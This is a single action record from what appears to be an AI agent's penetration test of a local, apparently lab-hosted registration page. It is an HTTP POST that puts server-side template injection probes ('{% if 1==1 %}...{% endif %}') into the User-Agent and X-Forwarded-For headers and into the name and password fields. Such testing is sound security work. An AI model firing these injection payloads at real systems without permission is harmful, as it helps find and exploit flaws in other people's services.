# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if response or step2 contains UA_SSTI/PASS_SSTI/NAME_SSTI rendered without template syntax","directly_call_identifier":"post_step1_header_injection_ua_password","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"\u003c|TOOL_PARAM_headers_iKJu|\u003e\nCookie: csrftoken=RI504twoLr1XDdJKMzyGE4yrkUKBZ4F6\nReferer: http://127.0.0.1:32795/accounts/register/step1/\nUser-Agent: {% if 1==1 %}UA_SSTI{% endif %}\nX-Forwarded-For: {% if 1==1 %}XFF_SSTI{% endif %}\n\u003c|TOOL_PARAM_headers_END_iKJu|\u003e","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=KMOclNh4lDPW399uPiPDYLrTL5912Zz5rkJ2f6DiWUGJwcI4rHd9sFPaVPJsRT41\u0026name={% if 1==1 %}NAME_SSTI{% endif %}\u0026password={% if 1==1 %}PASS_SSTI{% endif %}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32795/accounts/register/step1/"}}
```

